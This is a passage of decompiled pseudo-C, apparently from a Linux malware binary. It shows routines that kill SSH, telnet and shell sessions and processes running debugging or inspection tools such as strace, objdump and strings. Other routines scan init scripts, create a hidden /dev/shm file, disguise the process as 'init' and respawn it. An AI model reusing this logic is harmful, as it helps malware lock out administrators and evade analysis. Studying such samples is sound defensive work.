              if ((iVar2 == -1) || (iVar2 = FUN_00459f30(puVar6,0), iVar2 == -1)) goto LAB_00410ec6;
              iVar3 = FUN_00459ff0(iVar2,local_1060,0x3ff);
              FUN_00459d80(iVar2);
              if (iVar3 < 1) goto LAB_00410ec6;
              local_1060[iVar3] = 0;
              iVar2 = FUN_004043e7(local_1060,iVar3,"ExecStart");
              if ((iVar2 == -1) ||
                 (((iVar2 = FUN_004043e7(local_1060,iVar3,"/tmp"), iVar2 == -1 &&
                   (iVar2 = FUN_004043e7(local_1060,iVar3,"/var/tmp"), iVar2 == -1)) &&
                  (iVar2 = FUN_004043e7(local_1060,iVar3,"/dev/shm"), iVar2 == -1))))
              goto LAB_00410ec6;
            }
            else {
              FUN_0045a110(puVar6);
              FUN_0045c180(local_1060,0x1020,2,0x1020,"%s.wants",puVar6);
              puVar6 = local_1060;
            }
            FUN_0045a110(puVar6);
          }
        }
      }
      goto LAB_00410ec6;
    }
    FUN_004568d0(lVar4);
  }
  lVar4 = FUN_00456a30("/etc/init.d");
  if (lVar4 == 0) {
    if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
      return;
    }
  }
  else {
    while (lVar5 = FUN_00456c30(lVar4), lVar5 != 0) {
      if (*(char *)(lVar5 + 0x13) != '.') {
        lVar5 = lVar5 + 0x13;
        uVar1 = FUN_00404111(lVar5);
        iVar2 = FUN_004043e7(lVar5,uVar1,"network-dispatch");
        if (iVar2 == -1) {
          uVar1 = FUN_00404111(lVar5);
          iVar2 = FUN_004043e7(lVar5,uVar1,&DAT_00516722);
          if ((iVar2 == -1) && (iVar2 = FUN_004101a0(lVar5), iVar2 != 0)) {
            FUN_0045c180(local_1060,0x1000,2,0x1000,"/etc/init.d/%s",lVar5);
            FUN_0045a110(local_1060);
          }
        }
      }
    }
    if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
      FUN_004568d0(lVar4);
      return;
    }
  }
  FUN_0045c240();
}

// ---- FUN_00411419 @ 00411419 ----

undefined8 FUN_00411419(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  undefined8 uVar4;
  long in_FS_OFFSET;
  undefined1 local_260 [64];
  undefined1 local_220 [512];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0045c180(local_260,0x40,2,0x40,"/proc/%d/stat",param_1);
  iVar1 = FUN_00459f30(local_260,0);
  if (-1 < iVar1) {
    iVar2 = FUN_00459ff0(iVar1,local_220,0x1ff);
    FUN_00459d80(iVar1);
    if (0 < iVar2) {
      local_220[iVar2] = 0;
      pcVar3 = (char *)thunk_FUN_0043ede0(local_220,0x29);
      if (pcVar3 != (char *)0x0) {
        do {
          pcVar3 = pcVar3 + 1;
        } while (*pcVar3 == ' ');
        if (*pcVar3 != '\0') {
          do {
            pcVar3 = pcVar3 + 1;
          } while (*pcVar3 == ' ');
        }
        uVar4 = FUN_004205e0();
        goto LAB_004114cd;
      }
    }
  }
  uVar4 = 0;
LAB_004114cd:
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar4;
  }
  FUN_0045c240();
}

// ---- FUN_00411634 @ 00411634 ----

undefined1  [16] FUN_00411634(int param_1,char *param_2,ulong param_3,undefined8 param_4)

{
  undefined4 *puVar1;
  undefined1 auVar2 [16];
  int iVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  long lVar6;
  ulong uVar7;
  undefined **ppuVar8;
  char *pcVar9;
  undefined8 *puVar10;
  undefined1 auVar11 [16];
  
  if (*param_2 == '\0') {
    auVar2._8_8_ = 0;
    auVar2._0_8_ = param_3;
    return auVar2 << 0x40;
  }
  iVar3 = FUN_00457fa0();
  if ((((iVar3 != param_1) && (iVar3 = FUN_00457fb0(), iVar3 != param_1)) &&
      (iVar3 = FUN_0040fc8c(param_1), iVar3 == 0)) && (*param_2 != '\0')) {
    ppuVar8 = &PTR_DAT_0054a940;
    uVar4 = thunk_FUN_0043ec50(param_2);
    do {
      if (*ppuVar8 == (undefined *)0x0) {
        ppuVar8 = &PTR_DAT_0054a900;
        goto LAB_004116aa;
      }
      ppuVar8 = ppuVar8 + 1;
      iVar3 = FUN_004043e7(param_2,uVar4);
    } while (iVar3 == -1);
LAB_00411813:
    uVar7 = 1;
    goto LAB_00411aa9;
  }
  goto LAB_00411652;
LAB_004116aa:
  pcVar9 = *ppuVar8;
  if (pcVar9 == (char *)0x0) goto LAB_00411708;
  if (*pcVar9 != '\0') {
    iVar3 = FUN_004043e7(param_2,uVar4,pcVar9);
    if (iVar3 != -1) goto LAB_00411813;
    lVar6 = thunk_FUN_0043ede0(pcVar9,0x2f);
    if (lVar6 != 0) {
      pcVar9 = (char *)(lVar6 + 1);
    }
    if ((*pcVar9 != '\0') && (iVar3 = FUN_004043e7(param_2,uVar4,pcVar9), iVar3 != -1))
    goto LAB_00411813;
  }
  ppuVar8 = ppuVar8 + 1;
  goto LAB_004116aa;
LAB_00411708:
  for (puVar10 = &DAT_0055ccc0; pcVar9 = (char *)*puVar10, pcVar9 != (char *)0x0;
      puVar10 = puVar10 + 1) {
    lVar6 = thunk_FUN_0043ede0(pcVar9,0x2f);
    if (lVar6 != 0) {
      pcVar9 = (char *)(lVar6 + 1);
    }
    if ((*pcVar9 != '\0') && (iVar3 = FUN_004043e7(param_2,uVar4,pcVar9), iVar3 != -1))
    goto LAB_00411813;
  }
  for (puVar10 = &DAT_0055cf00; pcVar9 = (char *)*puVar10, pcVar9 != (char *)0x0;
      puVar10 = puVar10 + 1) {
    lVar6 = thunk_FUN_0043ede0(pcVar9,0x2f);
    if (lVar6 != 0) {
      pcVar9 = (char *)(lVar6 + 1);
    }
    if ((*pcVar9 != '\0') && (iVar3 = FUN_004043e7(param_2,uVar4,pcVar9), iVar3 != -1))
    goto LAB_00411813;
  }
  if (*param_2 != '\0') {
    lVar6 = 0;
    uVar4 = thunk_FUN_0043ec50(param_2);
    do {
      if (DAT_005574e0 <= (int)lVar6) {
        uVar5 = FUN_00457fa0();
        iVar3 = FUN_00411544(param_2,uVar4,uVar5);
        if (iVar3 == 0) {
          uVar5 = FUN_00457fb0();
          iVar3 = FUN_00411544(param_2,uVar4,uVar5);
          if (iVar3 == 0) goto LAB_00411652;
        }
        break;
      }
      puVar1 = &DAT_00557500 + lVar6;
      lVar6 = lVar6 + 1;
      iVar3 = FUN_00411544(param_2,uVar4,*puVar1);
    } while (iVar3 == 0);
    if (*param_2 != '\0') {
      iVar3 = thunk_FUN_0043ecd0(param_2,&DAT_00513d69,4);
      if ((iVar3 != 0) || ((param_2[4] != ' ' && (param_2[4] != '-')))) {
        uVar4 = thunk_FUN_0043ec50(param_2);
        iVar3 = FUN_004043e7(param_2,uVar4,"killall");
        if ((((iVar3 == -1) &&
             ((((iVar3 = FUN_004043e7(param_2,uVar4,"pkill"), iVar3 == -1 &&
                (iVar3 = FUN_004043e7(param_2,uVar4,"kill -"), iVar3 == -1)) &&
               (iVar3 = FUN_004043e7(param_2,uVar4,&DAT_00513d68), iVar3 == -1)) &&
              (((iVar3 = FUN_004043e7(param_2,uVar4,"kill("), iVar3 == -1 &&
                (iVar3 = FUN_004043e7(param_2,uVar4,&DAT_00513d74), iVar3 == -1)) &&
               ((iVar3 = FUN_004043e7(param_2,uVar4,"rmdir"), iVar3 == -1 &&
                ((iVar3 = FUN_004043e7(param_2,uVar4,"unlink"), iVar3 == -1 &&
                 (iVar3 = FUN_004043e7(param_2,uVar4,"chattr"), iVar3 == -1)))))))))) &&
            (iVar3 = FUN_004043e7(param_2,uVar4,"chmod 0"), iVar3 == -1)) &&
           (((((iVar3 = FUN_004043e7(param_2,uVar4,"taskkill"), iVar3 == -1 &&
               (iVar3 = FUN_004043e7(param_2,uVar4,"gcore"), iVar3 == -1)) &&
              (iVar3 = FUN_004043e7(param_2,uVar4,"systemctl stop"), iVar3 == -1)) &&
             (((iVar3 = FUN_004043e7(param_2,uVar4,"service stop"), iVar3 == -1 &&
               (iVar3 = FUN_004043e7(param_2,uVar4,"systemctl disable"), iVar3 == -1)) &&
              (((iVar3 = FUN_004043e7(param_2,uVar4,&DAT_00513dcb), iVar3 == -1 &&
                ((iVar3 = FUN_004043e7(param_2,uVar4,&DAT_00513dd0), iVar3 == -1 &&
                 (iVar3 = FUN_004043e7(param_2,uVar4,"strace"), iVar3 == -1)))) &&
               (iVar3 = FUN_004043e7(param_2,uVar4,"ltrace"), iVar3 == -1)))))) &&
            ((((iVar3 = FUN_004043e7(param_2,uVar4,&DAT_00513de3), iVar3 == -1 &&
               (iVar3 = FUN_004043e7(param_2,uVar4,"objdump"), iVar3 == -1)) &&
              (iVar3 = FUN_004043e7(param_2,uVar4,"readelf"), iVar3 == -1)) &&
             ((iVar3 = FUN_004043e7(param_2,uVar4,"strings "), iVar3 == -1 &&
              (iVar3 = FUN_004043e7(param_2,uVar4,&DAT_00513e00), iVar3 == -1)))))))) {
          iVar3 = FUN_004043e7(param_2,uVar4,"hexdump");
          uVar7 = (ulong)(iVar3 != -1);
          goto LAB_00411aa9;
        }
      }
      goto LAB_00411813;
    }
  }
LAB_00411652:
  uVar7 = 0;
LAB_00411aa9:
  auVar11._8_8_ = param_4;
  auVar11._0_8_ = uVar7;
  return auVar11;
}

// ---- FUN_00411ab4 @ 00411ab4 ----

undefined8
FUN_00411ab4(undefined4 param_1,undefined8 *param_2,undefined8 *param_3,undefined8 *param_4)

{
  int iVar1;
  int iVar2;
  long lVar3;
  undefined8 uVar4;
  char *pcVar5;
  long lVar6;
  long in_FS_OFFSET;
  char *local_2a8;
  undefined8 local_2a0 [4];
  undefined1 local_280 [64];
  undefined1 local_240 [512];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0045c180(local_280,0x40,2,0x40,"/proc/%d/stat",param_1);
  iVar1 = FUN_00459f30(local_280,0);
  if (-1 < iVar1) {
    iVar2 = FUN_00459ff0(iVar1,local_240,0x1ff);
    FUN_00459d80(iVar1);
    if (0 < iVar2) {
      local_240[iVar2] = 0;
      lVar3 = thunk_FUN_0043ede0(local_240,0x29);
      if (lVar3 != 0) {
        lVar6 = 0;
        pcVar5 = (char *)(lVar3 + 1);
        do {
          for (; *pcVar5 == ' '; pcVar5 = pcVar5 + 1) {
          }
          uVar4 = FUN_00420da0(pcVar5,&local_2a8,10);
          if (local_2a8 == pcVar5) goto LAB_00411b79;
          local_2a0[lVar6] = uVar4;
          lVar6 = lVar6 + 1;
          pcVar5 = local_2a8;
        } while (lVar6 != 4);
        *param_2 = local_2a0[1];
        *param_3 = local_2a0[2];
        *param_4 = local_2a0[3];
        uVar4 = 0;
        goto LAB_00411bb8;
      }
    }
  }
LAB_00411b79:
  uVar4 = 0xffffffff;
LAB_00411bb8:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar4;
  }
  FUN_0045c240();
}

// ---- FUN_00411eb4 @ 00411eb4 ----

void FUN_00411eb4(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  long in_FS_OFFSET;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  undefined1 local_34 [4];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00457970();
  cVar6 = '\0';
  cVar5 = iVar1 < 0;
  uVar4 = iVar1 == 0;
  if ((bool)uVar4) {
    iVar1 = FUN_00459f30("/dev/null",1);
    if (-1 < iVar1) {
      FUN_00459db0(iVar1,1);
      FUN_00459db0(iVar1,2);
      FUN_00459d80(iVar1);
    }
    cVar6 = '\0';
    cVar5 = '\0';
    uVar4 = 1;
    FUN_00456f80(param_1,param_1,param_2,param_3,0);
    iVar1 = FUN_00456d50(0x7f);
  }
  if (!(bool)uVar4 && cVar6 == cVar5) {
    iVar3 = 8;
    do {
      iVar2 = FUN_00459ce0(iVar1,local_34,1);
      if (iVar2 == iVar1) goto LAB_00411f79;
      FUN_004588a0(1);
      iVar3 = iVar3 + -1;
    } while (iVar3 != 0);
    FUN_004204e0(iVar1,9);
    FUN_00459ce0(iVar1,0,0);
  }
LAB_00411f79:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_00411f99 @ 00411f99 ----

void FUN_00411f99(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  long in_FS_OFFSET;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  undefined1 local_34 [4];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00457970();
  cVar6 = '\0';
  cVar5 = iVar1 < 0;
  uVar4 = iVar1 == 0;
  if ((bool)uVar4) {
    iVar1 = FUN_00459f30("/dev/null",2);
    if (iVar1 != -1) {
      FUN_00459db0(iVar1,0);
      FUN_00459db0(iVar1,1);
      FUN_00459db0(iVar1,2);
      FUN_00459d80(iVar1);
    }
    cVar6 = '\0';
    cVar5 = '\0';
    uVar4 = 1;
    FUN_00456f80(param_1,param_1,param_2,param_3,0);
    iVar1 = FUN_00456d50(1);
  }
  if ((bool)uVar4 || cVar6 != cVar5) {
LAB_00412086:
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      return;
    }
  }
  else {
    iVar3 = 8;
    do {
      iVar2 = FUN_00459ce0(iVar1,local_34,1);
      if ((iVar1 == iVar2) || (iVar2 == -1)) goto LAB_00412086;
      FUN_004588a0(1);
      iVar3 = iVar3 + -1;
    } while (iVar3 != 0);
    FUN_004204e0(iVar1,9);
    if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
      FUN_00459ce0(iVar1,0,0);
      return;
    }
  }
  FUN_0045c240();
}

// ---- FUN_0041210e @ 0041210e ----

void FUN_0041210e(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  long in_FS_OFFSET;
  undefined1 local_60 [64];
  long local_20;
  
  iVar2 = 5;
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  do {
    FUN_004204e0(param_1,9);
    FUN_0045b1c0(50000);
    FUN_0045c180(local_60,0x40,2,0x40,"/proc/%d",param_1);
    iVar1 = FUN_00459cf0(local_60,0);
    if (iVar1 != 0) break;
    iVar2 = iVar2 + -1;
  } while (iVar2 != 0);
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_00412198 @ 00412198 ----
void FUN_00412198(void)

{
  int iVar1;
  long lVar2;
  undefined4 *puVar3;
  byte bVar4;
  
  bVar4 = 0;
  FUN_0045a110("/dev/shm/.nswarm");
  iVar1 = FUN_00459f30("/dev/shm/.nswarm",0xc2,0x180);
  _DAT_0054f4b0 = iVar1;
  if (-1 < iVar1) {
    FUN_0045a650(iVar1,0x30);
    DAT_00558720 = (undefined4 *)FUN_0045ae70(0,0x30,3,1,iVar1,0);
    if (DAT_00558720 == (undefined4 *)0xffffffffffffffff) {
      DAT_00558720 = (undefined4 *)0x0;
    }
    else {
      puVar3 = DAT_00558720;
      for (lVar2 = 0xc; lVar2 != 0; lVar2 = lVar2 + -1) {
        *puVar3 = 0;
        puVar3 = puVar3 + (ulong)bVar4 * -2 + 1;
      }
    }
  }
  return;
}

// ---- FUN_00412900 @ 00412900 ----

void FUN_00412900(ulong param_1)

{
  ulong uVar1;
  long lVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  long lVar6;
  long lVar7;
  long in_FS_OFFSET;
  ulong local_80;
  long local_78;
  long local_70;
  undefined1 local_68 [8];
  long local_60;
  long local_58;
  undefined1 local_50 [32];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  local_80 = 0;
  local_78 = 0;
  local_70 = 0;
  FUN_00411ab4(param_1,&local_80,&local_78,&local_70);
  lVar2 = local_70;
  if (local_70 != 0) {
    lVar6 = FUN_00456a30("/proc");
    if (lVar6 != 0) {
      while( true ) {
        lVar7 = FUN_00456c30(lVar6);
        if (lVar7 == 0) break;
        if ((byte)(*(char *)(lVar7 + 0x13) - 0x31U) < 9) {
          iVar3 = FUN_004205e0(lVar7 + 0x13);
          if (1 < iVar3) {
            iVar4 = FUN_00457fa0();
            if (iVar4 != iVar3) {
              local_58 = 0;
              iVar4 = FUN_00411ab4(iVar3,local_68,&local_60,&local_58);
              if ((iVar4 == 0) && (lVar2 == local_58)) {
                FUN_004204e0(iVar3,9);
                FUN_004128b4(iVar3);
              }
            }
          }
        }
      }
      FUN_004568d0(lVar6);
    }
  }
  uVar1 = local_80;
  if (1 < (long)local_80) {
    iVar3 = FUN_00457f90();
    iVar4 = (int)uVar1;
    if (iVar3 != iVar4) {
      FUN_004204e0(-iVar4,9);
      FUN_004128b4(uVar1 & 0xffffffff);
    }
  }
  lVar2 = local_78;
  if (1 < local_78) {
    lVar6 = FUN_00456a30("/proc");
    if (lVar6 != 0) {
      while( true ) {
        lVar7 = FUN_00456c30(lVar6);
        if (lVar7 == 0) break;
        if ((byte)(*(char *)(lVar7 + 0x13) - 0x31U) < 9) {
          iVar3 = FUN_004205e0(lVar7 + 0x13);
          if (1 < iVar3) {
            iVar4 = FUN_00457fa0();
            if (iVar4 != iVar3) {
              local_60 = 0;
              iVar4 = FUN_00411ab4(iVar3,local_68,&local_60,&local_58);
              if ((iVar4 == 0) && (lVar2 == local_60)) {
                FUN_004204e0(iVar3,9);
                FUN_004128b4(iVar3);
              }
            }
          }
        }
      }
      FUN_004568d0(lVar6);
    }
  }
  iVar4 = 0xb;
  iVar3 = FUN_00411419(param_1 & 0xffffffff);
  do {
    if (iVar3 < 2) {
LAB_00412bb7:
      if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
        FUN_0045c240();
      }
      return;
    }
    iVar5 = FUN_004114f1(iVar3);
    if ((iVar5 != 0) || (iVar4 = iVar4 + -1, iVar4 == 0)) goto LAB_00412bb7;
    iVar5 = FUN_00410cfe(iVar3,local_50,0x20);
    if (iVar5 != 0) {
      iVar5 = FUN_00404125(local_50,"sshd");
      if (iVar5 == 0) {
        iVar5 = FUN_00404125(local_50,"dropbear");
        if (iVar5 == 0) {
          iVar5 = FUN_00404125(local_50,"telnetd");
          if (iVar5 == 0) {
            iVar5 = FUN_00404125(local_50,"in.telnetd");
            if (iVar5 == 0) {
              iVar5 = FUN_00404125(local_50,"login");
              if (iVar5 == 0) {
                iVar5 = FUN_00404125(local_50,"sh");
                if (iVar5 == 0) {
                  iVar5 = FUN_00404125(local_50,"bash");
                  if (iVar5 == 0) {
                    iVar5 = FUN_00404125(local_50,&DAT_00514855);
                    if (iVar5 == 0) goto LAB_00412ba9;
                  }
                }
              }
            }
          }
        }
      }
      FUN_004204e0(iVar3,9);
      FUN_004128b4(iVar3);
      goto LAB_00412bb7;
    }
LAB_00412ba9:
    iVar3 = FUN_00411419(iVar3);
  } while( true );
}

// ---- FUN_00412c6d @ 00412c6d ----

void FUN_00412c6d(int param_1)

{
  int iVar1;
  long lVar2;
  undefined1 *puVar3;
  int iVar4;
  undefined8 uVar5;
  int unaff_R12D;
  long in_FS_OFFSET;
  undefined1 uVar6;
  char cVar7;
  char cVar8;
  undefined1 local_3030 [4096];
  undefined1 local_2030 [4096];
  undefined1 local_1030 [4096];
  undefined8 local_30;
  
  local_30 = *(undefined8 *)(in_FS_OFFSET + 0x28);
  FUN_00458870();
  FUN_0045b700(0xf,"init");
  iVar1 = 0;
  do {
    iVar4 = iVar1 + 1;
    FUN_00459d80(iVar1);
    iVar1 = iVar4;
  } while (iVar4 != 0x400);
  FUN_004220e0(local_3030,0x1000,"%s",&DAT_00559740);
  lVar2 = FUN_0045a010("/proc/self/exe",local_2030,0xfff);
  if (0 < lVar2) {
    local_2030[lVar2] = 0;
    unaff_R12D = FUN_0045b8a0(0x800);
    if (unaff_R12D < 0) goto LAB_00412d88;
    FUN_004220e0(local_1030,0x1000,"%s",local_3030);
    puVar3 = (undefined1 *)thunk_FUN_0043ede0(local_1030,0x2f);
    if (puVar3 != (undefined1 *)0x0) {
      *puVar3 = 0;
    }
    FUN_0045b870(unaff_R12D,local_1030,0x240);
    goto LAB_00412d88;
  }
LAB_00412d1b:
  cVar8 = '\0';
  uVar5 = 0;
  cVar7 = '\0';
  uVar6 = 1;
  do {
    iVar1 = FUN_00456d50(uVar5);
    do {
      if (!(bool)uVar6 && cVar8 == cVar7) {
        param_1 = iVar1;
      }
LAB_00412d88:
      do {
        FUN_004588a0(0x1e);
        iVar1 = FUN_00459cf0(local_3030,0);
        if (iVar1 != 0) {
          FUN_00411da1(local_2030);
        }
        if (-1 < unaff_R12D) {
          do {
            lVar2 = FUN_00459ff0(unaff_R12D,local_1030,0x1000);
          } while (0 < lVar2);
          iVar1 = FUN_00459cf0(local_3030,0);
          if (iVar1 != 0) {
            FUN_00411da1(local_2030);
          }
        }
        iVar1 = FUN_004204e0(param_1);
      } while (iVar1 == 0);
      iVar1 = FUN_00459cf0(local_3030,1);
      if (iVar1 != 0) goto LAB_00412d1b;
      iVar1 = FUN_00457970();
      cVar8 = '\0';
      cVar7 = iVar1 < 0;
      uVar6 = iVar1 == 0;
    } while (!(bool)uVar6);
    cVar8 = '\0';
    cVar7 = '\0';
    uVar6 = 1;
    FUN_00457180(local_3030);
    uVar5 = 1;
  } while( true );
}

// ---- FUN_00412e5c @ 00412e5c ----

void FUN_00412e5c(undefined4 param_1,long param_2)

{
  long lVar1;
  long in_FS_OFFSET;
  undefined1 local_60 [64];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0045c180(local_60,0x40,2,0x40,"/proc/%d/ns/mnt",param_1);
  lVar1 = FUN_0045a010(local_60,param_2,0x7f);
  if (0 < lVar1) {
    *(undefined1 *)(param_2 + lVar1) = 0;
  }
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_00412ed0 @ 00412ed0 ----

long FUN_00412ed0(undefined4 param_1,undefined1 *param_2)

{
  long lVar1;
  long in_FS_OFFSET;
  undefined1 local_60 [64];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0045c180(local_60,0x40,2,0x40,"/proc/%d/exe",param_1);
  lVar1 = FUN_0045a010(local_60,param_2,0xfff);
  if (lVar1 < 1) {
    *param_2 = 0;
    lVar1 = 0;
  }
  else {
    param_2[lVar1] = 0;
  }
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return lVar1;
}

// ---- FUN_00413040 @ 00413040 ----

void FUN_00413040(undefined4 param_1)

{
  byte bVar1;
  uint uVar2;
  undefined1 *puVar3;
  int iVar4;
  undefined8 uVar5;
  uint uVar6;
  long lVar7;
  byte *pbVar8;
  undefined1 *puVar9;
  int iVar10;
  long lVar11;
  long in_FS_OFFSET;
  undefined1 local_5028 [20480];
  
  puVar3 = &stack0xffffffffffffffd8;
  do {
    puVar9 = puVar3;
    *(undefined8 *)(puVar9 + -0x1000) = *(undefined8 *)(puVar9 + -0x1000);
    puVar3 = puVar9 + -0x1000;
  } while (puVar9 + -0x1000 != local_5028);
  lVar11 = 0;
  iVar10 = 1;
  *(undefined8 *)(puVar9 + 0x3ff8) = *(undefined8 *)(in_FS_OFFSET + 0x28);
  *(undefined8 *)(puVar9 + -0x1098) = 0x41308a;
  FUN_00412f4b(param_1);
  *(undefined4 *)(puVar9 + -0x1088) = param_1;
  do {
    uVar2 = *(uint *)(puVar9 + lVar11 * 4 + -0x1088);
    if (0 < (int)uVar2) {
      *(undefined8 *)(puVar9 + -0x1098) = 0x4130ac;
      uVar5 = FUN_0041210e((ulong)uVar2);
      *(undefined8 *)(puVar9 + -0x1098) = uVar5;
      *(ulong *)(puVar9 + -0x10a0) = (ulong)uVar2;
      *(undefined8 *)(puVar9 + -0x10a8) = 0x4130d2;
      FUN_0045c180(puVar9 + 0x2f78,0x80,2,0x80,"/proc/%d/task/%d/children",uVar2);
      pbVar8 = puVar9 + 0x2ff8;
      *(undefined8 *)(puVar9 + -0x10a8) = 0x4130ea;
      iVar4 = FUN_004105d6(puVar9 + 0x2f78,pbVar8,0x1000);
      if (0 < iVar4) {
LAB_004130f6:
        if (*pbVar8 != 0) {
          while( true ) {
            uVar6 = *pbVar8 - 9;
            if (0x17 < (byte)uVar6) break;
            if ((0x800013UL >> ((ulong)uVar6 & 0x3f) & 1) == 0) goto LAB_00413114;
            pbVar8 = pbVar8 + 1;
          }
          if (*pbVar8 == 0) goto LAB_00413158;
LAB_00413114:
          *(undefined8 *)(puVar9 + -0x1098) = 0x41311c;
          uVar6 = FUN_004205e0(pbVar8);
          if ((1 < (int)uVar6 && uVar2 != uVar6) && (iVar10 < 0x1000)) {
            lVar7 = (long)iVar10;
            iVar10 = iVar10 + 1;
            *(uint *)(puVar9 + lVar7 * 4 + -0x1088) = uVar6;
          }
          for (; bVar1 = *pbVar8, (bVar1 & 0xdf) != 0; pbVar8 = pbVar8 + 1) {
            if ((char)bVar1 < '\v') {
              if ('\b' < (char)bVar1) break;
            }
            else if (bVar1 == 0xd) break;
          }
          goto LAB_004130f6;
        }
      }
    }
LAB_00413158:
    lVar11 = lVar11 + 1;
    if (iVar10 <= (int)lVar11) {
      if (*(long *)(puVar9 + 0x3ff8) == *(long *)(in_FS_OFFSET + 0x28)) {
        return;
      }
      *(undefined8 *)(puVar9 + -0x1098) = 0x41317c;
      FUN_0045c240();
    }
  } while( true );
}

// ---- FUN_0041318c @ 0041318c ----

int FUN_0041318c(undefined4 param_1,undefined8 param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  int iVar5;
  long in_FS_OFFSET;
  undefined1 local_1070 [64];
  char local_1030 [4096];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00412869(param_2);
  if (iVar1 != 0) {
    iVar5 = 0;
    FUN_0045c180(local_1070,0x40,2,0x40,"/proc/%d/maps",param_1);
    iVar2 = FUN_00459f30(local_1070,0);
    if (-1 < iVar2) {
      do {
        iVar3 = FUN_00459ff0(iVar2,local_1030,0x80);
        if (iVar3 < 1) break;
        lVar4 = 0;
        do {
          if (local_1030[lVar4] == '\n') {
            iVar5 = iVar5 + 1;
          }
          lVar4 = lVar4 + 1;
        } while ((int)lVar4 < iVar3);
      } while (iVar5 < 2);
      FUN_00459d80(iVar2);
      if (iVar5 != 0) goto LAB_0041326a;
    }
    iVar1 = FUN_00412ed0(param_1,local_1030);
    if (iVar1 != 0) {
      iVar1 = FUN_00410a91(local_1030);
      goto LAB_0041326a;
    }
  }
  iVar1 = 0;
LAB_0041326a:
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar1;
}

// ---- FUN_00413294 @ 00413294 ----

uint FUN_00413294(ulong param_1)

{
  char cVar1;
  char cVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  uint uVar7;
  int iVar8;
  char *pcVar9;
  long lVar10;
  int iVar11;
  undefined4 *puVar12;
  long in_FS_OFFSET;
  byte bVar13;
  char local_3100 [64];
  undefined4 local_30c0 [32];
  char local_3040 [4096];
  char local_2040 [4096];
  char local_1040 [4096];
  long local_40;
  
  bVar13 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_0040fc8c();
  if (iVar3 == 0) {
    iVar3 = FUN_00457fb0();
    if (iVar3 != (int)param_1) {
      local_3040[0] = '\0';
      local_3100[0] = '\0';
      local_2040[0] = '\0';
      FUN_00412ed0(param_1 & 0xffffffff,local_3040);
      FUN_00410cfe(param_1 & 0xffffffff,local_3100,0x40);
      FUN_00410db8(param_1 & 0xffffffff,local_2040,0x1000);
      if ((local_3040[0] == '\0') || (iVar3 = FUN_00410224(local_3040), iVar3 == 0)) {
        if ((local_2040[0] == '\0') ||
           ((iVar3 = FUN_004114f1(param_1 & 0xffffffff), iVar3 != 0 ||
            (iVar3 = FUN_00411634(param_1 & 0xffffffff,local_2040), iVar3 == 0)))) {
          if ((local_3100[0] != '\0') &&
             ((iVar3 = FUN_00412869(local_3100), iVar3 != 0 &&
              (iVar3 = FUN_0041318c(param_1 & 0xffffffff,local_3100), iVar3 != 0))))
          goto LAB_0041339b;
          cVar2 = local_3040[0];
          cVar1 = local_3100[0];
          if (local_3100[0] != '\0') {
            iVar3 = FUN_00412869(local_3100);
            if (iVar3 == 0) {
              if (cVar2 != '\0') goto LAB_004133fc;
LAB_004134c8:
              iVar3 = FUN_00412c32(local_3100);
              if (((((iVar3 == 0) || (iVar3 = FUN_00412217(local_3100,local_3040), iVar3 == 0)) &&
                   ((iVar3 = thunk_FUN_0043eb60(local_3100,"bash"), iVar3 != 0 &&
                    ((iVar3 = thunk_FUN_0043eb60(local_3100,"sh"), iVar3 != 0 &&
                     (iVar3 = thunk_FUN_0043eb60(local_3100,"dash"), iVar3 != 0)))))) &&
                  (iVar3 = thunk_FUN_0043eb60(local_3100,&DAT_00514855), iVar3 != 0)) &&
                 (((iVar3 = thunk_FUN_0043eb60(local_3100,"fish"), iVar3 != 0 &&
                   (iVar3 = thunk_FUN_0043eb60(local_3100,"busybox"), iVar3 != 0)) &&
                  (iVar3 = thunk_FUN_0043eb60(local_3100,"init"), iVar3 != 0)))) {
                if (cVar2 != '\0') goto LAB_0041371e;
                goto LAB_00413582;
              }
            }
            else {
              if (cVar2 == '\0') goto LAB_004132e5;
LAB_004133fc:
              lVar10 = thunk_FUN_0043ede0(local_3040,0x2f);
              pcVar9 = (char *)(lVar10 + 1);
              if (lVar10 == 0) {
                pcVar9 = local_3040;
              }
              iVar3 = thunk_FUN_0043ecd0(pcVar9,"qemu-",5);
